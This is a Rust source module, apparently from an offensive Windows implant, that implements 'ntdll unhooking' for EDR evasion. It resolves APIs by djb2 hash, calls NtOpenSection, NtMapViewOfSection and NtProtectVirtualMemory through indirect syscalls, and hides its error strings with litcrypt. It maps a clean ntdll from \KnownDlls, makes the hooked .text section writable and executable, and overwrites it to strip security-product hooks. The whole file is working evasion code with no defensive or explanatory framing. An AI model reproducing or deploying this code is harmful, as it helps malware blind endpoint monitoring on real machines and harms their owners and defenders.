use core::ffi::c_void;
use litcrypt2::lc;
use super::{api_resolve, syscalls};

const NTDLL_HASH: u32 = api_resolve::djb2(b"ntdll.dll");

const NT_OPEN_SECTION_HASH: u32 = api_resolve::djb2(b"NtOpenSection");
const NT_MAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtMapViewOfSection");
const NT_UNMAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtUnmapViewOfSection");
const NT_PROTECT_VM_HASH: u32 = api_resolve::djb2(b"NtProtectVirtualMemory");

const SECTION_MAP_READ: u32 = 0x0004;
const PAGE_EXECUTE_READWRITE: u32 = 0x40;
const PAGE_EXECUTE_READ: u32 = 0x20;
const OBJ_CASE_INSENSITIVE: u32 = 0x00000040;

#[repr(C)]
struct UnicodeString {
    length: u16,
    maximum_length: u16,
    buffer: *const u16,
}

#[repr(C)]
struct ObjectAttributes {
    length: u32,
    root_directory: *mut c_void,
    object_name: *mut UnicodeString,
    attributes: u32,
    security_descriptor: *mut c_void,
    security_quality_of_service: *mut c_void,
}

#[repr(C, packed(2))]
struct ImageDosHeader {
    e_magic: u16,
    _pad: [u16; 29],
    e_lfanew: i32,
}

#[repr(C)]
struct ImageNtHeaders64 {
    signature: u32,
    file_header: ImageFileHeader,
    optional_header: ImageOptionalHeader64,
}

#[repr(C)]
struct ImageFileHeader {
    machine: u16,
    number_of_sections: u16,
    _time_date_stamp: u32,
    _pointer_to_symbol_table: u32,
    _number_of_symbols: u32,
    size_of_optional_header: u16,
    _characteristics: u16,
}

#[repr(C)]
struct ImageOptionalHeader64 {
    _magic: u16,
    _pad: [u8; 110],
}

#[repr(C)]
struct ImageSectionHeader {
    name: [u8; 8],
    virtual_size: u32,
    virtual_address: u32,
    size_of_raw_data: u32,
    _pointer_to_raw_data: u32,
    _pad: [u32; 3],
    _characteristics: u32,
}

fn find_text_section(base: *const u8) -> Option<(u32, u32)> {
    unsafe {
        let dos = &*(base as *const ImageDosHeader);
        if dos.e_magic != 0x5A4D {
            return None;
        }
        let nt = &*(base.offset(dos.e_lfanew as isize) as *const ImageNtHeaders64);
        if nt.signature != 0x00004550 {
            return None;
        }

        let section_offset = dos.e_lfanew as usize
            + 4  // signature
            + core::mem::size_of::<ImageFileHeader>()
            + nt.file_header.size_of_optional_header as usize;

        let sections = base.add(section_offset) as *const ImageSectionHeader;
        let count = nt.file_header.number_of_sections;

        for i in 0..count as usize {
            let s = &*sections.add(i);
            if s.name[..5] == *b".text" {
                return Some((s.virtual_address, s.virtual_size));
            }
        }
        None
    }
}

pub fn unhook_ntdll() -> Result<(), String> {
    unsafe {
        let ntdll = match api_resolve::get_module_by_hash(NTDLL_HASH) {
            Some(m) => m as *const u8,
            None => return Err(lc!("e0")),
        };

        let sc_open = match syscalls::resolve_syscall(NT_OPEN_SECTION_HASH) {
            Some(s) => s,
            None => return Err(lc!("e1")),
        };
        let sc_map = match syscalls::resolve_syscall(NT_MAP_VIEW_HASH) {
            Some(s) => s,
            None => return Err(lc!("e2")),
        };
        let sc_unmap = match syscalls::resolve_syscall(NT_UNMAP_VIEW_HASH) {
            Some(s) => s,
            None => return Err(lc!("e3")),
        };
        let sc_protect = match syscalls::resolve_syscall(NT_PROTECT_VM_HASH) {
            Some(s) => s,
            None => return Err(lc!("e4")),
        };
        let sc_close = syscalls::resolve_syscall(api_resolve::djb2(b"NtClose"));

        let known_dlls_path: [u16; 22] = [
            0x5C, 0x4B, 0x6E, 0x6F, 0x77, 0x6E, 0x44, 0x6C,
            0x6C, 0x73, 0x5C, 0x6E, 0x74, 0x64, 0x6C, 0x6C,
            0x2E, 0x64, 0x6C, 0x6C, 0x00, 0x00,
        ];

        let mut us = UnicodeString {
            length: 20 * 2,
            maximum_length: 22 * 2,
            buffer: known_dlls_path.as_ptr(),
        };

        let mut oa = ObjectAttributes {
            length: core::mem::size_of::<ObjectAttributes>() as u32,
            root_directory: core::ptr::null_mut(),
            object_name: &mut us,
            attributes: OBJ_CASE_INSENSITIVE,
            security_descriptor: core::ptr::null_mut(),
            security_quality_of_service: core::ptr::null_mut(),
        };

        // NtOpenSection
        let mut section_handle: *mut c_void = core::ptr::null_mut();
        let status = syscalls::indirect_syscall_4(
            &sc_open,
            &mut section_handle as *mut _ as usize,
            SECTION_MAP_READ as usize,
            &mut oa as *mut _ as usize,
            0,
        );
        if status < 0 || section_handle.is_null() {
            return Err(format!("s0: 0x{:08x}", status as u32));
        }

        // NtMapViewOfSection
        let current_process = -1isize as usize;
        let mut clean_base: *mut c_void = core::ptr::null_mut();
        let mut view_size: u64 = 0;

        let status = syscalls::indirect_syscall_10(
            &sc_map,
            section_handle as usize,
            current_process,
            &mut clean_base as *mut _ as usize,
            0, 0, 0,
            &mut view_size as *mut _ as usize,
            1, // ViewShare
            0,
            0x02, // PAGE_READONLY
        );
        if status < 0 || clean_base.is_null() {
            if let Some(ref c) = sc_close {
                syscalls::nt_close(c, section_handle as isize);
            }
            return Err(format!("s1: 0x{:08x}", status as u32));
        }

        // Find .text section offsets
        let (text_rva, text_size) = match find_text_section(ntdll) {
            Some(t) => t,
            None => {
                syscalls::indirect_syscall_4(&sc_unmap, current_process, clean_base as usize, 0, 0);
                return Err(lc!("e5"));
            }
        };

        let hooked_text = ntdll.add(text_rva as usize) as *mut u8;
        let clean_text = (clean_base as *const u8).add(text_rva as usize);

        // NtProtectVirtualMemory → RWX
        let mut protect_base = hooked_text as *mut c_void;
        let mut protect_size = text_size as usize;
        let mut old_protect: u32 = 0;

        let status = syscalls::indirect_syscall_7(
            &sc_protect,
            current_process,
            &mut protect_base as *mut _ as usize,
            &mut protect_size as *mut _ as usize,
            PAGE_EXECUTE_READWRITE as usize,
            &mut old_protect as *mut _ as usize,
            0,
            0,
        );
        if status < 0 {
            syscalls::indirect_syscall_4(&sc_unmap, current_process, clean_base as usize, 0, 0);
            return Err(format!("s2: 0x{:08x}", status as u32));
        }

        // Overwrite hooked .text with clean copy
        core::ptr::copy_nonoverlapping(clean_text, hooked_text, text_size as usize);

        // Restore RX
        let mut protect_base = hooked_text as *mut c_void;
        let mut protect_size = text_size as usize;
        let mut dummy: u32 = 0;

        syscalls::indirect_syscall_7(
            &sc_protect,
            current_process,
            &mut protect_base as *mut _ as usize,
            &mut protect_size as *mut _ as usize,
            PAGE_EXECUTE_READ as usize,
            &mut dummy as *mut _ as usize,
            0,
            0,
        );

        // Unmap clean copy
        syscalls::indirect_syscall_4(&sc_unmap, current_process, clean_base as usize, 0, 0);

        // Close section handle (using pre-resolved NtClose)
        if let Some(ref c) = sc_close {
            syscalls::nt_close(c, section_handle as isize);
        }

        Ok(())
    }
}
